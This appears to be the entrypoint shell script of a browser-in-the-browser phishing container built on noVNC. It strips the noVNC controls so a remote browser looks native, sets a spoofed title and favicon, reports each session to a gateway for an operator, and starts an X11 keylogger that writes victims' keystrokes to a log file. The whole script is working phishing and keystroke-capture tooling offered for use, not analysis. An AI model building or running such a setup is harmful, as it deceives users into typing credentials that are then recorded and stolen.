#!/bin/sh
TITLE=$1
sed -i 's/<\/head>/<style>#noVNC_control_bar, #noVNC_control_bar_handle, .noVNC_panel, #noVNC_status { display: none !important; }<\/style><\/head>/' /opt/noVNC/index.html 2>/dev/null || true
sed -i "s|<title>.*</title>|<title>$TITLE</title>|" /opt/noVNC/index.html 2>/dev/null || true

# Optional custom favicon: put file in ./icons and set WEBSITE_FAVICON to its filename in .env
if [ -n "${FAVICON_FILENAME:-}" ] && [ -f "/opt/bitb-custom-icons/$FAVICON_FILENAME" ]; then
  cp "/opt/bitb-custom-icons/$FAVICON_FILENAME" /opt/noVNC/app/images/icons/master_icon.png 2>/dev/null || true
  cp "/opt/bitb-custom-icons/$FAVICON_FILENAME" /opt/noVNC/app/images/icons/favicon.ico 2>/dev/null || true
  sed -i 's|<head>|<head><link rel="icon" type="image/png" href="app/images/icons/master_icon.png">|' /opt/noVNC/index.html 2>/dev/null || true
  # Apply favicon again after init (cont-init.d overwrites noVNC); 99- runs last
  cat > /etc/cont-init.d/99-bitb-favicon.sh << 'BITB_FAVICON_EOF'
#!/bin/sh
if [ -n "${FAVICON_FILENAME:-}" ] && [ -f "/opt/bitb-custom-icons/$FAVICON_FILENAME" ]; then
  cp "/opt/bitb-custom-icons/$FAVICON_FILENAME" /opt/noVNC/app/images/icons/master_icon.png 2>/dev/null || true
  cp "/opt/bitb-custom-icons/$FAVICON_FILENAME" /opt/noVNC/app/images/icons/favicon.ico 2>/dev/null || true
  sed -i 's|<head>|<head><link rel="icon" type="image/png" href="app/images/icons/master_icon.png">|' /opt/noVNC/index.html 2>/dev/null || true
fi
BITB_FAVICON_EOF
  chmod +x /etc/cont-init.d/99-bitb-favicon.sh
fi

# Heartbeat loop: notify gateway every 30s so admin can track last-seen and detect idle sessions
if [ -n "${GATEWAY_HEARTBEAT_URL:-}" ] && [ -n "${BITB_SESSION_ID:-}" ]; then
  (
    while true; do
      curl -sf -X POST "${GATEWAY_HEARTBEAT_URL}?session=${BITB_SESSION_ID}" >/dev/null 2>&1 || true
      sleep 30
    done
  ) &
fi

# Start X11 keylogger once display is up (wait for X, then run in background)
(
  while [ ! -S /tmp/.X11-unix/X0 ]; do sleep 1; done
  DISPLAY=:0 exec python3 /usr/local/bin/bitb-keylogger.py /opt/bitb-keylogs/keylog.txt
) &

exec /init "$@"
